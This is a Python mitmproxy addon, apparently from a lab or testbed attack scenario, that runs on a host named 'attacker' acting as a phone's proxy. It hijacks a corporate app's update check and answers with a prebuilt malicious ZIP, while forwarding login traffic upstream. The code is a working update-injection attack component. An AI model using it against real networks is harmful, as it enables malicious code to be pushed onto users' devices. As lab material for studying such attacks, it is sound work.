"""
mitmproxy addon for `attacker`, configured as the smartphone's global
HTTP proxy (see ansible/after_clone.yml). Two different behaviors
depending on the request:

1. Anything whose path contains "/update/" (corp-app's update check,
   stage 1-2): answered directly, locally, from the prebuilt malicious
   ZIP at UPDATE_ZIP_PATH - mitmproxy never even attempts to connect
   upstream for these, so the fake hostname corp-app requests
   ("update.corp-app.internal") never needs to resolve.

2. Everything else (in particular corp-app's login call to
   http://api-server:5000/login) is left untouched and mitmproxy
   forwards it upstream as a normal proxy would. This is what lets the
   smartphone - which is only on byod_net - actually reach api-server:
   attacker sits on both byod_net and perimeter_net, so it can relay
   the request even though the phone itself cannot route there
   directly.

Run with: mitmdump -s mitm_inject.py --listen-port 8080
"""
from mitmproxy import http

UPDATE_PATH_MARKER = "/update/"
UPDATE_ZIP_PATH = "/opt/attacker-tools/update_package.zip"


def request(flow: http.HTTPFlow) -> None:
    if UPDATE_PATH_MARKER not in flow.request.path:
        return  # not the update check: let mitmproxy forward it upstream

    with open(UPDATE_ZIP_PATH, "rb") as f:
        body = f.read()

    flow.response = http.Response.make(
        200,
        body,
        {"Content-Type": "application/zip"},
    )
